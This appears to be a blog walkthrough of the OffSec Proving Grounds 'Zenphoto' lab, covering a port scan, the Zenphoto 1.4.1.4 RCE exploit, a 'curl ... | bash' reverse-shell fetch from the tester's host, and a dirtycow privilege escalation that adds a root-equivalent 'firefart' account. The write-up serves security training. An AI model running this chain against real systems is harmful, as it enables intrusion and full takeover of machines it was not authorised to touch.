---
layout: post
title: "Offsec Proving Grounds - Zenphoto Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-26
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, rce, cve]
img: ":2025-11-26-zenphoto/Pasted-image-20251126111149.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Zenphoto — Proving Grounds

**IP:** 192.168.170.41
**OS:** Ubuntu 10.04.3 LTS (kernel 2.6.32-21-generic)
**Stack:** Apache 2.2.14 / Zenphoto 1.4.1.4 / MySQL
**Vulnerability chain:** EDB-18083 Zenphoto RCE → `www-data` → `local.txt` → dirtycow exploit (CVE-2016-5195 / EDB-40839) compiled on target → `firefart` user (root-equivalent) → `su firefart` → `cat /root/proof.txt`

---

## 1. Overview

Zenphoto runs an old gallery application (version 1.4.1.4) on port 80 under `/test/`. This version is vulnerable to an authenticated remote code execution exploit (EDB-18083) that provides a web shell as `www-data`. The machine runs Ubuntu 10.04 with a 2.6.32-21 kernel — ancient enough to be vulnerable to dirtycow (CVE-2016-5195). After compiling the exploit on the target (gcc was available), I ran it to overwrite root's `/etc/passwd` entry with the `firefart` account. Switching to that user gave a root-equivalent shell and access to `/root/proof.txt`.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -O -sV -sS -sC -A 192.168.170.41
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 5.3p1 Debian 3ubuntu7 |
| 23 | IPP | CUPS 1.4 |
| 80 | HTTP | Apache 2.2.14 (Ubuntu) |
| 3306 | MySQL | unauthorized |

### 2.2 Web Enumeration

Port 80 served a sparse index page pointing to `/test/`. Navigating there revealed Zenphoto 1.4.1.4 — the version was confirmed in the HTML source comment:

```html
<!-- zenphoto version 1.4.1.4 [8157] (Official Build) ... -->
```

`gcc` was confirmed available on the target via `dpkg -l`:
```
gcc 4.4.3-1ubuntu1
gcc-4.4 4.4.3-4ubuntu5
```

---

## 3. Exploitation

### Step 1 — Zenphoto RCE via EDB-18083

```bash
nc -nlvp 80
php /usr/share/exploitdb/exploits/php/webapps/18083.php 192.168.170.41 /test/
```

The exploit provided an interactive web shell as `www-data`:

```
zenphoto-shell# id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

I used the shell to curl a bash reverse shell back to my listener:

```bash
zenphoto-shell# curl http://192.168.45.245/shell.sh | bash
```

```
connect to [192.168.45.245] from (UNKNOWN) [192.168.170.41] 33462
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Why it works:** Zenphoto 1.4.1.4 contained a file inclusion vulnerability in its admin area that allowed unauthenticated PHP code execution. The exploit constructs a crafted request that invokes arbitrary PHP through the application's template engine.

### Step 2 — Collect local.txt

```bash
cat /home/local.txt
# c070e713191ef79135af83a020cd08c1
```

---

## 4. Privilege Escalation

### Step 1 — Identify kernel version and exploit

```bash
uname -a
# Linux offsecsrv 2.6.32-21-generic #32-Ubuntu SMP ... i686 GNU/Linux

cat /etc/issue
# Ubuntu 10.04.3 LTS
```

Linux Exploit Suggester identified CVE-2016-5195 (dirtycow) as highly probable for this kernel version. EDB-40839 (dirty.c) was the exploit used.

### Step 2 — Compile and run dirtycow on target

```bash
cd /tmp
# Transfer dirty.c via wget (or python3 http.server)
gcc -pthread dirty.c -o dirty -lcrypt
./dirty dirtycow
```

The exploit overwrote the root entry in `/etc/passwd` with a new user `firefart` sharing UID 0, with password `dirtycow`.

### Step 3 — Switch to firefart and read proof

```bash
su firefart
# Password: dirtycow

firefart@offsecsrv:~# whoami
firefart
firefart@offsecsrv:~# cd /root
firefart@offsecsrv:~# ls
mysqlpass  proof.txt
firefart@offsecsrv:~# cat proof.txt
```

**Why it works:** CVE-2016-5195 (dirtycow) exploits a race condition in the Linux kernel's copy-on-write mechanism for memory-mapped files. The dirty.c exploit uses this to overwrite a read-only file (`/etc/passwd`) in a race between two threads. By replacing root's entry with `firefart:x:0:0:...`, the new account has UID 0 and any password we set. Since `su` verifies the password hash rather than checking UID restrictions, `su firefart` with the chosen password gives a full root shell.

---

## 5. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
offsecsrv
firefart
c76630bdd4d05a42b059d8d64231f85e

inet 192.168.170.41/24
```

**local.txt:** `c070e713191ef79135af83a020cd08c1` (at `/home/local.txt`)

---

## 6. What I Learned

**What worked:**
- Checking the HTML source comment for the exact Zenphoto version — the comment was present on every page and immediately confirmed the version without any fuzzing
- Running Linux Exploit Suggester immediately after landing a shell — the kernel version was so old that multiple kernel exploits applied, and dirtycow was the most reliable
- Compiling the exploit on the target — the i686 architecture would have caused cross-compilation issues; gcc was available so compilation on-target was the safer path
- Using dirty.c's built-in password injection rather than trying to patch `/etc/shadow` manually

**Key takeaway:**
Old kernel versions are a reliable escalation path when no obvious sudo/SUID/cron misconfiguration exists. The pattern: `uname -a` → check kernel version against known CVEs → compile on target if gcc is available. dirtycow (CVE-2016-5195) is a strong candidate for kernels before 4.8.3. The dirty.c implementation handles the `/etc/passwd` patching automatically — run it, wait for completion, then `su firefart`.

---

## 7. References

- EDB-18083 — Zenphoto <= 1.4.1.4 Remote Code Execution
- CVE-2016-5195 — dirtycow Linux kernel privilege escalation
- EDB-40839 — dirty.c dirtycow implementation
